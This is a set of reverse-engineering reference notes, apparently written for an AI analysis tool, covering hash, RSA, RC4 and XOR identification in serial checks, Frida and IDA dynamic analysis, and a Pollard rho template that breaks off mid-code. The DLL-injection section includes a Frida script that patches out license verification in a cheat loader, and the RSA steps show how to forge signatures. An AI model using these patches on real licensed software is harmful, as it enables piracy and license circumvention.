- 几个初始化常量？（MD5 有 4 个，SHA1 有 5 个）
- 循环次数？（MD5 64 步，SHA1 80 步）
- 输出长度？（MD5 16 字节，SHA1 20 字节）

### 步骤 2：快速对比验证（强制）

用**标准库**对测试输入计算，与程序的实际输出对比：

```python
import hashlib
test_input = b"test"  # 用一个简单输入
standard_result = hashlib.md5(test_input).hexdigest()
# 对比：standard_result 是否与程序对同一输入的输出一致？
```

**对比方法**：
- 如果有动态分析能力（调试器/Frida/code cave）→ 直接喂测试输入到程序，读取 hash 函数输出
- 如果只能静态分析 → 确认输入数据后用标准库计算，追踪程序对输出做了什么

### 步骤 3：根据对比结果分支

- **一致** → 算法是标准实现，直接用标准库计算目标值。跳到数据流追踪。
- **不一致** → 算法有变体，进入"差异定位"流程。

### 差异定位流程（仅在步骤 2 不一致时执行）

按以下顺序排查差异点（**不要逐项检查所有常量**，只查到差异即停）：

| 检查项 | 方法 | 常见变体 |
|--------|------|---------|
| 1. padding | 追踪 bit_count / msg_len 计算 | padding bug（如 `bit_count = (len+1)*8` 而非 `len*8`） |
| 2. init 常量 | 检查前 4 个/5 个初始化值 | 自定义 init 值（替换标准值） |
| 3. 输入构造 | 确认 hash 的输入到底是什么 | 输入拼接方式不同（如 username + reversed(username)） |
| 4. round function | 对比每轮的操作 | 自定义轮函数（较少见） |
| 5. 字节序 | 检查 store/load 是否 little-endian | 大端序存储 |

**每检查一项后重新对比验证**。找到差异点后立即用修正后的实现重新计算。

---

## MD5 + 比较

### 识别特征

- 4 个初始化常量：`0x67452301`, `0xEFCDAB89`, `0x98BADCFE`, `0x10325476`
- 64 个轮常量（T table）
- 4 轮变换，每轮 16 步

### 常见变体

| 变体 | 说明 | 逆向注意 |
|------|------|---------|
| 比较全部 16 字节 | `memcmp(md5, expected, 16)` | 需要完整的 MD5 碰撞 |
| 比较前 8 字节 | `memcmp(md5, expected, 8)` | 只需要匹配前半部分 |
| 转为 hex 字符串再比较 | 每字节 → 2 hex 字符，共 32 字符 | 需要 hex 编码后再比对 |
| 分开使用前后半 | 前 8 字节用于一个检查，后 8 用于另一个 | 分别分析两个检查的逻辑 |
| sscanf 解析 | `sscanf(serial, "%lx%lx%lx", &a, &b, &c)` | 输入被解析为多个十六进制整数 |

### MD5 Context 结构

```
offset 0:   state[4]     — 4 个 uint32（16 字节）
offset 16:  count[2]     — 2 个 uint32（8 字节，位计数）
offset 24:  buffer[64]   — 64 字节输入缓冲区
offset 88:  digest[16]   — MD5_Final 后的 16 字节摘要
```

### 逆向策略

1. **先做快速对比验证**（上述步骤 2）
2. 确认 MD5 的输入（哪个字符串/数据被哈希）
3. 确认 MD5 的输出用在哪里（全部 16 字节？前 8？转 hex？sscanf 解析？）
4. 确认比较目标（硬编码值？动态计算值？GF(2) 线性变换？）

---

## RSA 签名验证

### 识别特征

- 常量 `65537`（`0x10001`）— 最常见的公钥指数
- 大数运算（多字整数乘法、模幂）
- `modpow` 函数：`base^exp mod n`

### 常见变体

| 变体 | 公式 | 逆向策略 |
|------|------|---------|
| 公钥验证 | `sig^e mod n == expected` | 找到 n → 分解 n → 计算 d → 伪造 sig |
| 私钥签名 | `msg^d mod n` | 找到 n、d |
| 数字字符串签名 | `BigInt(digits)^e mod n` | digits 是十进制大整数 |

### 逆向步骤

1. 找到模数 n（十六进制字符串或大端字节序列）
2. 分解 n → 得到 p、q（用 `factordb.com` 或 Python `sympy.factorint`）
3. 计算 `d = pow(e, -1, (p-1)*(q-1))`
4. 计算签名 `sig = pow(target, d, n)`
5. 验证：`pow(sig, e, n) == target`

---

## RC4

### 识别特征

- **KSA**：256 字节 S-box 初始化 + 两指针交换
- **PRGA**：i/j 双指针递增 + 交换 + XOR

### 伪代码

```python
# KSA
S = list(range(256))
j = 0
for i in range(256):
    j = (j + S[i] + key[i % len(key)]) % 256
    S[i], S[j] = S[j], S[i]

# PRGA
i = j = 0
for byte in data:
    i = (i + 1) % 256
    j = (j + S[i]) % 256
    S[i], S[j] = S[j], S[i]
    k = S[(S[i] + S[j]) % 256]
    output.append(byte ^ k)
```

### 关键特性

- **对称**：加密 = 解密（同一密钥）
- **密钥长度可变**：1-256 字节

### 逆向策略

1. 找到 RC4 密钥（通常硬编码）
2. 找到被加密/解密的数据
3. 用相同密钥重新加密/解密

---

## Base64 编解码

### 识别特征

- 字母表字符串：`ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/`
- 4 字符 → 3 字节映射
- `=` 填充字符

### 逆向注意

- 常用于编码 Serial（二进制 → ASCII）
- 解码后数据通常包含加密密文 + 数字签名

---

## Hex 编解码

### 识别特征

- 查找表：`0123456789ABCDEF`（或小写）
- 每字节拆为高/低 nibble

### 常见用途

- 二进制数据（MD5 hash）→ hex 字符串比较
- hex 字符串 → 大整数（RSA 比较）

---

## 组合模式

### 最常见组合

```
Base64Decode(Serial)
  → 前 N 字节：RC4 解密 → 与 MD5(Name) 的某部分比较
  → 后续字节：十进制数字字符串 → BigInt(digits)^e mod n == BigIntFromHex(MD5(Name))
```

### 识别策略

1. **从字符串反推**：找到 Base64 字母表 → 引用函数 → 确认 Base64
2. **从常量反推**：找到 MD5 init 常量 → 确认 MD5
3. **从大数反推**：找到 `65537` → modpow → 确认 RSA
4. **从 S-box 反推**：256 字节初始化循环 → 确认 RC4
5. **从 hex 表反推**：`0123456789ABCDEF` → hex 编解码

### 数据流追踪

**关键**：逐字节追踪比较操作，确认两个操作数分别来自哪里。不要假设——从反编译代码中确认。

---

## 验证策略（强制）

> 完整的验证决策树、方案模板和判断标准见 `verification-patterns.md`。
> 本节保留核心原则：

2. **绝对禁止**作弊式验证（用自己重实现代码验证自己重实现结果）
3. 已定位目标地址且校准 hook、核对 ABI/签名与输入后，可读返回值作一次观察；用正负对照和原程序行为交叉验证，单次返回值不保证结论可靠

### 模拟执行 vs 手动重实现

**何时手动重实现**（必须满足至少一条）:
- Unicorn 无法模拟（特殊硬件指令、自修改代码）
- 需要大量测试不同输入（Unicorn 单次调用开销大）
- 需要理解算法内部细节以进行修改

**其他情况** → 优先模拟执行（避免重实现引入 bug）。

<!-- from custom-xor-cipher-reversal.md -->
# Custom XOR Cipher Reversal

## Pattern: Repeating XOR with Per-Byte Key Transformation

Some protectors use a repeating XOR key where the key state mutates after each byte.

### Algorithm (observed in GH_Loader / NetEase aimbot injector)

```
Initial key: 24 bytes loaded from .rdata + constant
Transform per byte:  key[i] = (0x25 - key[i] * 0x53) & 0xFF   for ALL 24 bytes
XOR:                  data[j] ^= key[j % 24]
```

Key insight: the transform is applied to ALL 24 key bytes before each XOR, making the key stateful and position-dependent.

### Reversal Steps

1. Find the key material in .rdata (usually near string constants)
2. Identify the transform constants (look for `imul` + `sub` patterns near the XOR loop)
3. Check for AVX/SSE path (may use `vpmullw` + `psubb` for parallel transform)
4. Both scalar and SIMD paths produce the same result — verify by comparing outputs

### Identification Heuristics

- Loop structure: outer loop over data bytes, inner loop over key length (typically 16/24/32)
- Transform constants often small primes (0x53=83, 0x25=37)
- AVX path loads constants from memory: multiplier bytes (all same value) and base bytes (all same value)
- Key length determined by `cmp r8d, 0x18` (24) or similar

### Code Pattern (x86-64)

```asm
; Inner transform loop
0x140006240:  movsxd rax, r8d          ; key index
0x140006243:  lea rdx, [key_buf]
0x140006248:  add rdx, rax
0x14000624b:  movzx eax, byte [rdx]
0x14000624e:  imul ecx, eax, 0x53      ; multiply by constant
0x140006251:  mov eax, 0x25             ; base value
0x140006256:  sub al, cl                ; subtract
0x140006258:  mov byte [rdx], al        ; store back
0x14000625a:  inc r8d
0x14000625d:  cmp r8d, 0x18            ; key length
0x140006261:  jl 0x140006240

; XOR with cycling key
0x140006263:  movzx eax, byte [rsp + r9 + key_offset]
0x140006269:  xor byte [r10 + rdata], al
0x14000626d:  inc r9
; r9 mod key_len via: r9 * 0xAAAAAAAAAAAAAAAB >> 61
```

### Python Implementation

```python
def decrypt_xor_transform(encrypted, key_init):
    key = bytearray(key_init)
    decrypted = bytearray(len(encrypted))
    for i in range(len(encrypted)):
        for j in range(len(key)):
            key[j] = (0x25 - key[j] * 0x53) & 0xFF
        decrypted[i] = encrypted[i] ^ key[i % len(key)]
    return bytes(decrypted)
```

<!-- from dll-injection-runtime-patching.md -->
# DLL Injection & Runtime Memory Patching with Frida

## When to Use

Target is a DLL injector (like GH_Loader) that:
- Injects encrypted DLLs into host processes
- Runs an embedded HTTP server for license/verification
- Uses packed/obfuscated DLLs (section RSize=0 on disk)

## Workflow

### Phase 1: Static Analysis of Loader

```
1. Detect PE type and sections (python struct parsing)
2. Check for VMP/UPX signatures
3. Extract strings: license, auth, api, inject, process names
4. Identify embedded resources (RCDATA sections)
5. Decrypt resources if custom encryption is used
```

### Phase 2: Decrypt Embedded Payload

Custom XOR cipher pattern (24-byte repeating key):
```python
# Common pattern: key transformation per byte
key[i] = (constant - (key[i] * multiplier)) & 0xFF
data[i] ^= key[i % key_length]
```

Find the key in .rdata section near string constants. The transformation
constants are often loaded via `movabs` instructions before the XOR loop.

### Phase 3: Runtime Analysis with Frida

**Hook strategy (in priority order):**
1. `Module.findExportByName()` throws TypeError on Frida 17.x — use `mod.enumerateExports()` instead
2. Hook network APIs: `send`, `recv`, `WSASend`, `connect`, `getaddrinfo`
3. Hook file APIs: `CreateFileW`, `WriteFile` for config/license paths
4. Hook crypto: `CryptCreateHash` for hash verification
5. If ALL hooks show 0 traffic → DLL uses direct syscalls. Skip to Phase 4.

**Enumerate modules to find injected DLL:**
```javascript
Process.enumerateModules().forEach(function(m) {
    if (m.path.indexOf("suspicious_path") !== -1) {
        console.log("Found: " + m.base + " size=0x" + m.size.toString(16));
    }
});
```

### Phase 4: Memory Dump & Static Analysis of Runtime Code

When DLL sections have RSize=0 (packed/encrypted on disk):
1. Dump from runtime: `addr.readByteArray(size)` in chunks
2. Save as binary file
3. Analyze the dump with standard tools (rafind2, strings, pattern search)

**Key patterns to search in dump:**
- Response templates: `{"ok":false`, `{"ok":true`, `"expires_at"`
- Verification strings: `"license"`, `"valid"`, `"hwid"`, `"Server rejected"`
- Code patterns: `84 c0 0f 84` (test al,al + je) near CALL instructions

### Phase 5: Code Patching

**Find the verification function:**
1. Locate response template strings in data section
2. Find LEA instructions referencing them (scan .text for `48 8D` / `4C 8D` with RIP-relative)
3. Trace back to find the CALL + test + je pattern

**Patch targets (in priority order):**
1. **Conditional jump NOP**: `0f 84 xx xx xx xx` → `90 90 90 90 90 90` (6-byte NOP)
2. **Branch inversion**: `75` (jne) → `eb` (jmp) to force success path
3. **Return value force**: `84 c0` (test al,al) → `b0 01` (mov al,1)
4. **NULL check bypass**: NOP the `je` after `test rax,rax` for allocation checks

**Apply patches with Frida:**
```javascript
Memory.patchCode(addr, size, function(ptr) {
    ptr.writeByteArray([0x90, 0x90, ...]); // NOPs
});
```

## Critical Pitfalls

| Problem | Cause | Fix |
|---------|-------|-----|
| Hooks show 0 traffic despite server responding | DLL uses direct syscalls bypassing ntdll/ws2_32 | Patch memory directly, don't hook APIs |
| Patch causes timeout/hang | Success path needs data only populated by real verify | Patch the verify function itself, not just the branch |
| Server stops responding after patches | Multiple conflicting patches corrupted state | Restart process, apply all patches atomically at startup |
| Response missing required fields (e.g. expires_at) | Patched the wrong branch or template | Find the COMPLETE success template and ensure code reaches it |
| `Memory.scan` finds 0 results for known strings | Strings are constructed at runtime or in different encoding | Use manual byte scanning in execute_code instead |
| Offset calculation wrong (address vs file offset) | PE sections have different file offsets than RVAs | Always parse section headers to convert RVA↔FOffset |
| Patching packed DLL binary has no effect | RSize=0 sections are unpacked at runtime | Must patch in-memory after DLL loads, not on disk |

## Anti-Pattern: Incremental Patching

**DO NOT** patch one thing, test, patch another, test... This corrupts the process state.

**DO**: Analyze ALL needed patches first (from dump), then apply ALL at once when process is fresh.

## Template: Auto-Patch Frida Script

```javascript
// Wait for DLL → apply all patches → report success
var base = null;
function findDLL() {
    Process.enumerateModules().forEach(function(m) {
        if (m.path.indexOf("TARGET") !== -1) base = m.base;
    });
    return base !== null;
}

function applyPatches() {
    // Patch 1: NOP conditional jump
    Memory.patchCode(base.add(OFFSET1), 6, function(ptr) {
        ptr.writeByteArray([0x90,0x90,0x90,0x90,0x90,0x90]);
    });
    // Patch 2: Force branch
    Memory.patchCode(base.add(OFFSET2), 1, function(ptr) {
        ptr.writeByteArray([0xeb]);
    });
}

if (findDLL()) { applyPatches(); }
else {
    var iv = setInterval(function() {
        if (findDLL()) { clearInterval(iv); setTimeout(applyPatches, 2000); }
    }, 500);
}
```

<!-- from dynamic-analysis-frida.md -->
# 动态分析策略 — Frida 模式

> 需要目标进程插桩且具备隔离、版本适配与观测器校准时读取。IDA 断点追踪是另一选择，见 `dynamic-analysis.md`；动态切换条件见 `packer-handling.md`。
> **GUI 交互经验与 `dynamic-analysis.md` 保持一致。**
> **验证结果时的完整决策树见 `verification-patterns.md`。**
> **Hook 注入参数和 Hook 读取结果的模板见 `verification-patterns.md` 的"方案 C1"章节。**

## 触发条件

目标问题需要运行时观测时（IDA 不可用也可以是原因之一）：

1. **算法验证**：静态分析推导出算法后，需要用实际输入/输出对比验证
2. **运行时恢复**：目标代码静态不可见且有写后执行证据，观察目标区域；不预设完整 dump 或 OEP（见 `packer-handling.md`）
3. **运行时数据追踪**：需要追踪特定函数的参数、返回值、内存状态
4. **GUI 程序自动化**：需要向 GUI 控件输入数据并读取结果

---

## GUI 程序分析策略（优先级排序）

> **以下策略与 `dynamic-analysis.md` 中的 GUI 策略保持一致，但使用 Frida 实现。**

### 策略 1（首选）：Hook 比较逻辑地址

**原理**：绕过整个 GUI 交互，用 `Interceptor.attach` hook 比较函数。

**Frida 实现**：

```javascript
Interceptor.attach(ptr(compare_addr), {
    onEnter: function(args) {
        // 仅示意：先核实函数签名、ABI、地址和参数来源；不能直接假设为比较操作数
        send({
            type: "compare",
            arg0: args[0].toInt32(),
            arg1: args[1].toInt32()
        });
    }
});
```

### 策略 2：GUI 自动化（Win32 API）

**关键经验（已验证，与 IDA 调试器文档一致）**：

#### 编辑控件文本设置

⚠ **`SetDlgItemTextA` 对 MFC 编辑控件可能不生效**（返回成功但内容未更新）。

**正确做法**：用 `SendMessage(WM_SETTEXT)` 直接发到编辑控件句柄：

```javascript
var user32 = Process.getModuleByName("user32.dll");
var SendMessageA = new NativeFunction(
    user32.getExportByName("SendMessageA"),
    "pointer", ["pointer", "uint", "pointer", "pointer"]
);
var WM_SETTEXT = 0x000C;
var textPtr = Memory.allocUtf8String("my_input");
var hwndEdit = GetDlgItem(hwndDialog, controlId);
SendMessageA(hwndEdit, WM_SETTEXT, ptr(0), textPtr);
```

#### 触发按钮点击

**禁止** `SendMessageA(BM_CLICK)` — 同步调用，MessageBox 会阻塞 JS 线程。

**正确做法**：用 `PostMessageA` 发送 `WM_COMMAND`（异步）：

```javascript
var PostMessageA = new NativeFunction(
    user32.getExportByName("PostMessageA"),
    "int", ["pointer", "uint", "pointer", "pointer"]
);
var WM_COMMAND = 0x0111;
PostMessageA(hwnd, WM_COMMAND, ptr(btnId), btn);
```

#### 读取结果

用 `EnumWindows` 遍历 `#32770`（Dialog）窗口读取标题。

---

## Frida 版本适配（Frida 16 → 17）

> **完整的 API 变化速查见 `frida-17x-api.md`。**

Frida 17 对 API 做了破坏性变更，核心两点：

### 1. Module 静态方法已移除

```javascript
// ❌ 16.x 可用，17.x 报错
Module.getExportByName(null, "memcmp");
Module.findExportByName("user32.dll", "SendMessageA");

// ✅ 17.x 正确用法
Process.getModuleByName("user32.dll").getExportByName("SendMessageA");
Process.getModuleByName("libc.so").getExportByName("memcpy");
```

### 2. Bridge（Java/ObjC/Swift）不再内置

Python SDK 中需要 ObjC Bridge 时，必须用 `frida.Compiler` 编译 TypeScript：
```typescript
import ObjC from "frida-objc-bridge";
```
详见 `frida-17x-api.md` 的 "Bridge API" 章节。纯 Native Hook（Interceptor）不受影响。

### 未变化的 API（可继续使用）

| API | 状态 |
|-----|------|
| `ptr(0xaddr).readU8()` / `.readByteArray(n)` | ✅ 无变化 |
| `Memory.alloc()` / `Memory.allocUtf8String()` | ✅ 无变化 |
| `Process.getModuleByName()` / `.enumerateModules()` | ✅ 无变化 |
| `Interceptor.attach` / `.detach` | ✅ 无变化 |
| `NativeFunction` | ✅ 无变化 |

---

## 加壳程序动态分析模式

### 核心流程

```
spawn(挂起) → attach → create_script → resume → 轮询解壳 → dump/hook
```

### 检测解壳完成

轮询入口点地址的字节，直到变为合法指令：

```javascript
var b = ptr(0x401610).readU8();
if (b === 0x55) {
    // 解壳完成
}
```

或使用 `scripts/frida_unpack.py` 的内置监控机制。

---

## NativeFunction 调用限制

### 加壳/SEH 程序中的崩溃风险

在加壳或使用 SEH 的程序中，`NativeFunction` 直接调用可能崩溃：
- 原因：Frida JIT 机制与程序自身的 SEH handler 冲突
- 症状：`script has been destroyed` 或进程崩溃

### 替代方案

1. **Hook + 输入模拟**：用 `Interceptor.attach` hook 目标函数，通过 GUI 自动化触发
2. **纯 Python 本地验证**：在 Python 中重新实现算法，不依赖进程内调用
3. **Unicorn 模拟**：在 Unicorn CPU 模拟器中执行

---

## 进程清理模板

每次 Frida 脚本执行必须有严格超时和清理：

```python
import frida, time, os

pid = frida.spawn(target)
session = frida.attach(pid)
script = session.create_script(js_code)
script.load()
frida.resume(pid)

try:
    time.sleep(max_wait)
except Exception:
    pass
finally:
    try:
        session.detach()
    except Exception:
        pass
    if os.name == "nt":
        os.system(f"taskkill /PID {pid} /F >nul 2>&1")
    else:
        os.system(f"kill -9 {pid} 2>/dev/null")
```

**关键原则**：
- 超时后必须 kill 进程（GUI 程序不会自行退出）
- `session.detach()` 必须在 finally 中

<!-- from dynamic-analysis.md -->
# 动态分析策略 — IDA 调试器

> AI 编排器在需要动态分析时通过 Read 工具按需加载。
> 先按 `protection-detection-methodology.md` 和 `packer-handling.md` 确认动态实验要回答的问题、目标范围与观测器校准。IDA 适合可调试的本地目标；需要进程插桩时可选 `dynamic-analysis-frida.md`，没有固定先后顺序。

## 触发条件

1. **目标代码不可见**：有目标相关写后执行/运行时解码证据且满足隔离及校准前提时，观察写入与执行窗口；dump 只是可选产物
2. **算法验证**：静态分析推导出算法后，需要用实际输入/输出对比验证
3. **运行时数据追踪**：需要追踪特定函数的参数、返回值、内存状态
4. **GUI 程序交互**：需要向 GUI 控件输入数据并读取结果

## 方案选择

| 方案 | 适用场景 | 前置条件 |
|------|---------|---------|
| IDA 内置调试器 | 可断点的本地目标、调用追踪与内存检查 | 可用调试环境、目标进程可达、断点及观测点校准 |
| Frida | 目标进程插桩、装载期或参数追踪 | 版本匹配、attach/spawn 可用、hook 覆盖经过校准 |
| 双机调试 (kd) | Windows 内核驱动（.sys）逆向 | 隔离 VM、调试链路与内核版本匹配 |

按问题与环境选取观察手段；观测失败先检查覆盖范围与环境，不等同于目标行为不存在：
- 读取 `dynamic-analysis-frida.md`
- **目标是内核驱动时**：读取 `kernel-driver-analysis.md`

---

## GUI 程序分析策略（优先级排序）

> **以下策略按优先级排序，优先使用高优先级方法。低优先级方法是高优先级失败后的回退方案。**
> **GUI 交互经验在本文档和 `dynamic-analysis-frida.md` 中保持一致。**
> **验证结果时的完整决策树见 `verification-patterns.md`。**

### 策略 0（最先尝试）：定位验证函数

在尝试任何 GUI 操作之前，先通过静态分析（decompile/xrefs/strings）定位验证函数。
一旦定位到，直接走"直接调用路径"（Hook 注入参数 + Hook 读返回值），避免 GUI 操作。

**常见验证函数定位方法**:
1. strings 追踪: 找 "Correct"/"Wrong"/"Success" 等字符串 → xrefs_to → 找到引用函数
2. imports 追踪: 找 GetDlgItemTextA/GetWindowTextA → 谁调用它们 → 追踪到验证逻辑
3. Button 点击回调: 找 WM_COMMAND 处理 → BN_CLICKED 分支 → 追踪到验证函数

### 策略 1（首选）：Hook 比较逻辑地址

**原理**：绕过整个 GUI 交互流程，直接 hook 程序内部的比较/验证函数。

**适用条件**：已定位到比较函数的地址（通过 decompile/xrefs/strings 追踪）

**实现方式 — Code Cave 代码注入**：

在 `.text` 段的零填充区域（code cave）写入 shellcode，修改比较点处的指令跳转到 shellcode：

```python
import ida_bytes
import ida_dbg
import struct

def inject_code_cave(target_addr, cave_addr, hook_code_bytes):
    ida_bytes.put_bytes(cave_addr, hook_code_bytes)
    jmp_rel = cave_addr - (target_addr + 5)
    jmp_bytes = b"\xE9" + struct.pack("<i", jmp_rel)
    ida_bytes.put_bytes(target_addr, jmp_bytes)
```

**关键经验**：
- Code cave 地址选择：`.text` 段末尾的零填充区域（通常可用 `read_data` bytes 模式扫描找空区域）
- 32-bit 进程注入时注意地址范围（32-bit 地址 < 0x80000000）
- 注入的代码执行完后需要跳回原流程或直接退出

**优势**：不依赖 GUI 控件、不受 WoW64 断点限制、不依赖 Windows 消息机制

### 策略 2：GUI 自动化（Win32 API）

**适用条件**：无法定位比较逻辑，或需要通过 GUI 触发特定流程

**关键经验（已验证）**：

#### 编辑控件文本设置

⚠ **`SetDlgItemTextA` 对 MFC 编辑控件可能不生效**（调用返回成功但控件内容未更新，WM_GETTEXTLENGTH 返回 0）。

**正确做法**：用 `SendMessage(WM_SETTEXT)` 直接发到编辑控件句柄：

```python
import ctypes
user32 = ctypes.windll.user32

WM_SETTEXT = 0x000C
hwnd_edit = user32.GetDlgItem(hwnd_dialog, control_id)
user32.SendMessageA(hwnd_edit, WM_SETTEXT, 0, text_buffer)
```

**验证方法**：设置后用 `GetWindowTextLengthA` 或 `WM_GETTEXTLENGTH` 检查控件实际内容。

#### 触发按钮点击

**正确做法**：用 `PostMessageA` 发送 `WM_COMMAND`（异步，不阻塞）：

```python
WM_COMMAND = 0x0111
user32.PostMessageA(hwnd_dialog, WM_COMMAND, btn_id, hwnd_btn)
```

**禁止** `SendMessageA(BM_CLICK)` — 同步调用，如果按钮处理弹出 MessageBox 会阻塞。

#### 读取结果

按钮点击后程序可能弹出 MessageBox。用 `EnumWindows` 遍历 `#32770`（Dialog）窗口读取标题。

### 策略 3（最后手段）：手动交互 + 断点读取

**适用条件**：自动化方法全部失败

**方法**：
1. IDA 调试器启动程序，GUI 正常显示
2. 在目标函数设断点
3. 手动在 GUI 中输入数据并操作
4. 断点命中后读取寄存器和内存

---

## IDA 内置调试器

### 核心优势

- 零额外依赖（IDA 自带调试器模块）
- dump 后数据直接在 IDA 内，无需重新加载
- 使用标准 OS 调试 API（Windows: Win32 Debug API, Linux: ptrace），不被反 Frida 检测
- 可在 IDA headless 模式下运行（IDA headless + idalib（禁止 idat -A））

### 已知限制

- **WoW64 调试限制**：64-bit 环境调试 32-bit 进程时，硬件断点和 INT3 断点可能不工作。遇到时切换到 code cave 注入方式
- **反调试检测**：部分壳使用 `IsDebuggerPresent`、`NtQueryInformationProcess` 等检测调试器。遇到时切换到 Frida
- **仅限本地**：IDA 调试器只能调试本地进程
- **平台绑定**：Windows 调试器只能调试 Windows 程序

### 事件驱动调试模型（强制）

IDA 调试器使用**事件驱动模型**，而非轮询。核心模式：

```python
import ida_dbg
import ida_ida

class MyHook(ida_dbg.DBG_Hooks):
    def dbg_run_to(self, pid, tid=0, ea=0):
        ida_dbg.refresh_debugger_memory()
        pc = ida_dbg.get_reg_val("EIP")  # 或 "RIP"（64-bit）
        # ... 处理断点命中 ...
        ida_dbg.request_exit_process()
        ida_dbg.run_requests()

    def dbg_process_exit(self, pid, tid, ea, code):
        return 0

def _load_debugger():
    if ida_ida.inf_get_filetype() == ida_ida.f_PE:
        ida_dbg.load_debugger("win32", 0)
    elif ida_ida.inf_get_filetype() == ida_ida.f_ELF:
        ida_dbg.load_debugger("linux", 0)
    elif ida_ida.inf_get_filetype() == ida_ida.f_MACHO:
        ida_dbg.load_debugger("mac", 0)

_load_debugger()
hook = MyHook()
hook.hook()
ida_dbg.run_to(target_addr)

while ida_dbg.get_process_state() != 0:
    ida_dbg.wait_for_next_event(1, 0)

hook.unhook()
```

**关键点**：
- **必须调用 `ida_dbg.load_debugger()`**：根据文件类型加载对应调试器插件
- **使用 `DBG_Hooks` 回调**：不在外部轮询，在回调中处理事件
- **headless 事件循环**：`ida_dbg.wait_for_next_event(1, 0)` 驱动事件
- **在回调中用 `request_*` + `run_requests()`**：如 `request_exit_process()` + `run_requests()`

### 核心 IDAPython 调试 API

| API | 用途 |
|-----|------|
| `ida_dbg.load_debugger(plugin, opts)` | 加载调试器插件（"win32"/"linux"/"mac"） |
| `ida_dbg.run_to(ea)` | 运行到指定地址（启动进程 + 临时断点） |
| `ida_dbg.add_bpt(ea)` | 添加断点 |
| `ida_dbg.del_bpt(ea)` | 删除断点 |
| `ida_dbg.get_reg_val(name)` | 读寄存器（EIP/RIP/EAX/RAX 等） |
| `ida_dbg.set_reg_val(name, val)` | 写寄存器 |
| `ida_dbg.refresh_debugger_memory()` | 刷新内存视图（断点命中后必须调用） |
| `ida_dbg.wait_for_next_event(wf, timeout)` | headless 事件循环驱动 |
| `ida_dbg.DBG_Hooks` | 事件回调基类 |
| `ida_dbg.request_continue_process()` | 请求继续运行 |
| `ida_dbg.request_exit_process()` | 请求终止进程 |

配合 `ida_bytes.get_bytes(ea, size)` 在断点命中时读取任意内存。

### 脱壳场景：debug_dump.py

项目内置 IDA 调试器脱壳脚本：`scripts/debug_dump.py`

```bash
IDA_OEP_ADDR=0x401000 IDA_OUTPUT="task-dir/unpacked.exe" \
  -L"task-dir/debug_dump.log" "<目标文件>.i64"
```

**功能**：加载调试器 → 运行到 OEP → dump 所有段 → 重建 PE → 写入输出。

**注意**：输出 PE 不含 IAT 重建，仅用于 IDA 加载分析。

<!-- from ecdlp-pollard-rho.md -->
# Pollard's rho 算法模板

> ECDLP 特定的并行实现细节。通用 DP 策略和线程数选择见 `technology-selection.md`。
> 前置知识：`ecdlp-solving.md` §1-§4。

---

## 核心思想

多个线程各自从独立随机起点出发，沿椭圆曲线随机游走。每个线程只记录"特殊点"（Distinguished Points）到共享 DP 表。当两个不同线程记录了相同的 DP 时（碰撞），即可求解离散对数。

## DP 策略

- **判定条件**: 点 P 的 x 坐标低 d bit 全零时记录 — `(P.x & DP_MASK) == 0`
- **DP mask 选择**: `d = 曲线位数/2 - 4`（如 64-bit 曲线 → d=28，DP_MASK=0xFFFFFFF）
  - d 太小 → DP 表太大（每几步就记录一次）
  - d 太大 → 碰撞太慢（很久才遇到 DP）
- **记录频率**: 约每 `2^d` 步记录一次 DP
- **DP 表大小**: 预期总步数 `√n`，除以 `2^d`，即 `√n / 2^d` 个条目

## 线程数选择

```
线程数 = min(CPU 核心数, 曲线位数 / 8, 16)
```

- 8 线程通常比单线程快 ~50x（实测: 40s vs ~33min）
- 超过 CPU 核心数无意义（反而变慢）
- 不超过 16（DP 表碰撞率下降）

## 碰撞检测

- 各线程的 DP 点写入**共享哈希表**（以点 x 坐标为 key）
- 新 DP 与已有 DP 比较 y 坐标：
  - y 相同 → 同一点，同一线程内的 Floyd 碰撞（无用，跳过）
  - y 不同 → 不同路径到达同一点（有效碰撞，可求解 k）
- 线程安全：`CRITICAL_SECTION`（Windows）或 `pthread_mutex`（Linux）保护 DP 表写入

## 终止检测

- 共享原子标志 `g_found`（`volatile int`）
- 任一线程找到有效碰撞后设置标志
- 其他线程每 1000 步检查一次标志，发现后退出

## 结果计算

碰撞发现后，由发现碰撞的线程计算 k：
1. 线程 A 记录: DP = a₁·G + b₁·target
2. 线程 B 记录: DP = a₂·G + b₂·target
3. 如果 DP 相同: (a₁-a₂)·G = (b₂-b₁)·target
4. k = (a₁-a₂) · (b₂-b₁)⁻¹ mod n

---

## Python 原型（用于验证正确性）

```python
def pollard_rho(G, n, target_x, curve_add, curve_mul):
    """Pollard's rho 求解 ECDLP: 找 k 使得 (k*G).x mod n == target_x"""
    from random import randint

    def step(P, a, b):
        partition = P[0] % 3
        if partition == 0:
            return curve_add(P, G), (a + 1) % n, b
        elif partition == 1:
            return curve_double(P), (2 * a) % n, (2 * b) % n
        else:
            return curve_add(P, target_point), a, (b + 1) % n

    tortoise = (curve_mul(randint(1, n-1), G), 0, 0)
    hare = step(*step(*tortoise))

    while tortoise[0] != hare[0]:
        tortoise = step(*tortoise)
        hare = step(*step(*hare))

    # 恢复 k
    # ...
```

## C 模板（并行 Pollard's rho + DP，生产用）

> 完整可编译模板。仿射坐标，MSVC 兼容（`__umul128`），跨平台（`#ifdef _WIN32`）。

```c
#include <stdio.h>
#include <stdint.h>
#include <stdlib.h>
#include <string.h>

#ifdef _WIN32
#include <windows.h>
#include <intrin.h>
#else
#include <pthread.h>
#endif

/* ===== 曲线参数（按目标修改）===== */
#define P_VAL 0xC564EEF070E69193ULL  /* 素数 p */
#define N_VAL 0xC564EEF19A080B07ULL  /* 阶 n */
#define A_VAL 0ULL                   /* 曲线参数 a */
#define B_VAL 0ULL                   /* 曲线参数 b */

/* DP 参数 */
#define DP_BITS  28                  /* d = 曲线位数/2 - 4 */
#define DP_MASK  ((1ULL << DP_BITS) - 1)
#define MAX_DP   (1 << 18)           /* DP 表最大条目数 */
#define MAX_THREADS 16

/* ===== 仿射坐标点 ===== */
typedef struct { uint64_t x, y; } Point;
typedef struct { uint64_t a, b; } Coeff;  /* 游走系数: P = a*G + b*T */

/* ===== 128-bit 模运算（MSVC 兼容）===== */
#ifdef _WIN32
static uint64_t p_val = P_VAL;
static void barrett_init(void) { /* MSVC 用 _udiv128 */ }
static inline uint64_t mod_mul(uint64_t a, uint64_t b) {
    uint64_t hi, lo; lo = _umul128(a, b, &hi);
    uint64_t rem; _udiv128(hi, lo, p_val, &rem); return rem;
}
#else
static uint64_t p_val = P_VAL;
static void barrett_init(void) { /* GCC 用 __int128 */ }
static inline uint64_t mod_mul(uint64_t a, uint64_t b) {
